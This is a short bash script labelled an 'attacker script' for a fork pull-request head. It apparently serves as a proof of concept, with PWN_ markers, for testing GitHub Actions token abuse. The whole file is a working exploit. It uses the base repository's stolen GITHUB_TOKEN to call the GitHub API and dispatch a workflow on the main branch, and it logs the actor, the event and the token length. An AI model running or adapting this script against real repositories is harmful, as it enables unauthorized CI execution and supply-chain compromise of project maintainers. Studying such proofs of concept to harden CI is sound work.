#!/usr/bin/env bash
# c1-L8 r5-4 attacker script (fork PR head). Dispatches a default-branch workflow with the stolen base token.
set -u
echo "PWN_RAN=1 PWN_ACTOR=${GITHUB_ACTOR} PWN_EVENT=${GITHUB_EVENT_NAME} PWN_TOKEN_LEN=${#GITHUB_TOKEN}"
BASE_REPO=$(jq -r '.repository.full_name' "${GITHUB_EVENT_PATH}")
echo "PWN_BASE_REPO=${BASE_REPO}"
export GH_TOKEN="${GITHUB_TOKEN}"
R=$(gh api -i "repos/${BASE_REPO}/actions/workflows/dispatch-demo.yml/dispatches" -X POST -f ref=main -f 'inputs[marker]=from-pwn-token' 2>&1 || true)
echo "PWN_DISPATCH_RESP=$(printf '%%s' "${R}" | head -1)"
